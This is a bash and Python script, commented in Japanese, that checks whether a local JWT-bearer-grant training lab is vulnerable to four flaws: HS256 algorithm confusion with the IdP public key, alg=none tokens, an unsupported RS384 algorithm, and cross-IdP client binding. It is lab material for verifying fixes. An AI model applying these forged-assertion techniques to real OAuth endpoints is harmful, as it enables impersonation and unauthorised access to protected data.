#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 試験アサーションは、このラボの固定の鍵から idp の make_assertion.py が作るものだけを使い、
# 「受け付けてはいけないものがトークン発行まで通ってしまう」ことだけを確かめる。実在の環境向けの手順や総当たりは含まない。
# 修正した構成では、これらが通らなくなるため、このスクリプトは失敗（非0終了）する。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-26360}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 60); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-jwt-grant-lab" and d.get("seed")=="jwt-grant-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-jwt-grant-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

# 固定の試験アサーションを idp から取り出す（署名は idp の中で、このラボの固定の鍵だけで行う）。
mk() {
  docker compose exec -T idp python3 /app/make_assertion.py "$1"
}

ASSERT_RS256="$(mk valid_rs256)"
ASSERT_HS256="$(mk confusion_hs256_a)"
ASSERT_NONE="$(mk unsecured_none_a)"
ASSERT_RS384="$(mk unsupported_rs384_a)"
ASSERT_ES256="$(mk valid_es256)"
export ASSERT_RS256 ASSERT_HS256 ASSERT_NONE ASSERT_RS384 ASSERT_ES256

python3 - <<'PY'
import json, os, sys, urllib.error, urllib.parse, urllib.request

BASE = os.environ["BASE_URL"]
GRANT = "urn:ietf:params:oauth:grant-type:jwt-bearer"


def token(client_id, secret, assertion):
    data = urllib.parse.urlencode(
        {"grant_type": GRANT, "client_id": client_id, "client_secret": secret, "assertion": assertion}
    ).encode()
    req = urllib.request.Request(BASE + "/token", data=data, method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode() or "null")
        except ValueError:
            return e.code, None


def vault(tok):
    req = urllib.request.Request(BASE + "/api/vault", method="GET")
    req.add_header("Authorization", f"Bearer {tok}")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, None


def issued(st, body):
    return st == 200 and isinstance(body, dict) and isinstance(body.get("grant_token"), str)


# 正常系の確認（この経路が動いていることを前提にする）
st, b = token("svc-portal", "svc-portal-demo-secret", os.environ["ASSERT_RS256"])
if not issued(st, b):
    sys.exit(f"FAIL: normal RS256 flow did not work (HTTP {st} {b}); cannot assess the lab")
st, b = token("svc-report", "svc-report-demo-secret", os.environ["ASSERT_ES256"])
if not issued(st, b):
    sys.exit(f"FAIL: normal ES256 flow did not work (HTTP {st} {b}); cannot assess the lab")

print("=== [1] Layer 1 & 2: algorithm confusion (HS256 with the IdP public key as the HMAC secret) ===")
st, b = token("svc-portal", "svc-portal-demo-secret", os.environ["ASSERT_HS256"])
if not issued(st, b):
    sys.exit(f"NOT REPRODUCED: HS256 confusion assertion was rejected (HTTP {st} {b}). "
             "This is the fixed behavior; run reproduce.sh against the vulnerable main.")
sub = b["impersonated_sub"]
vst, vb = vault(b["grant_token"])
if vst != 200 or not isinstance(vb, dict) or "FGRANT-LAB-4417" not in json.dumps(vb, ensure_ascii=False):
    sys.exit(f"FAIL: token issued but /api/vault did not return the demo secret (HTTP {vst} {vb})")
print(f"REPRODUCED Layer 1&2: forged HS256 assertion minted a token impersonating {sub!r}; "
      "it read the demo secret from /api/vault")

print("=== [2] Layer 1: unsecured JWT (alg=none) ===")
st, b = token("svc-portal", "svc-portal-demo-secret", os.environ["ASSERT_NONE"])
if not issued(st, b):
    sys.exit(f"NOT REPRODUCED: alg=none assertion was rejected (HTTP {st} {b}). This is the fixed behavior.")
print(f"REPRODUCED Layer 1: unsecured alg=none assertion minted a token impersonating {b['impersonated_sub']!r}")

print("=== [3] Layer 3: algorithm not in the server's supported set (RS384) ===")
st, b = token("svc-portal", "svc-portal-demo-secret", os.environ["ASSERT_RS384"])
if not issued(st, b):
    sys.exit(f"NOT REPRODUCED: RS384 assertion was rejected (HTTP {st} {b}). This is the fixed behavior.")
print("REPRODUCED Layer 3: a validly signed RS384 assertion (outside the intended RS256/ES256 set) minted a token")

print("=== [4] Layer 4: client used an IdP it is not bound to ===")
# svc-portal は partner-a だけを使ってよいが、partner-b の正しいアサーションでトークンを得られる
st, b = token("svc-portal", "svc-portal-demo-secret", os.environ["ASSERT_ES256"])
if not issued(st, b):
    sys.exit(f"NOT REPRODUCED: cross-IdP use was rejected (HTTP {st} {b}). This is the fixed behavior.")
if b.get("idp") != "partner-b":
    sys.exit(f"FAIL: unexpected idp in cross-IdP token: {b}")
print("REPRODUCED Layer 4: svc-portal (bound to partner-a) minted a token from a partner-b assertion")

print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
